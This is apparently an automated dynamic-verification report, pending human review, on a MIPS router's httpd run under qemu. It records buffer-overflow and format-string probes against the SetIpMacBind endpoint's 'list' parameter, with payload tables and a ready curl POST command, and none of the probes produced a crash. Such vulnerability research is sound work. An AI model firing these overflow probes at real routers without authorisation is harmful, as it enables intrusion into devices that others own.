# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 0 · `sub_48E628` → strcpy[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(list) · via `a2` · 端点 `SetIpMacBind`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `list` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `list` = `A\BBBBBBBBBBBB…（200B）` | 未崩溃 |  |
| `list` = `CCCCCCCCCCCCCC…（512B）` | 未崩溃 |  |
| `list` = `A\DDDDDDDDDDDD…（1024B）` | 未崩溃 |  |
| `list` = `EEEEEEEEEEEEEE…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetIpMacBind" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "list=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA%5CB"
```

## 链 4 · `sub_48E628` → sprintf[fmt]

- 结论：**未打出崩溃**
- 源：websGetVar(list) · via `v8` · 端点 `SetIpMacBind`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `list` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `list` = `A\BBBBBBBBBBBB…（200B）` | 未崩溃 |  |
| `list` = `CCCCCCCCCCCCCC…（512B）` | 未崩溃 |  |
| `list` = `A\DDDDDDDDDDDD…（1024B）` | 未崩溃 |  |
| `list` = `EEEEEEEEEEEEEE…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetIpMacBind" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "list=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA%5CB"
```

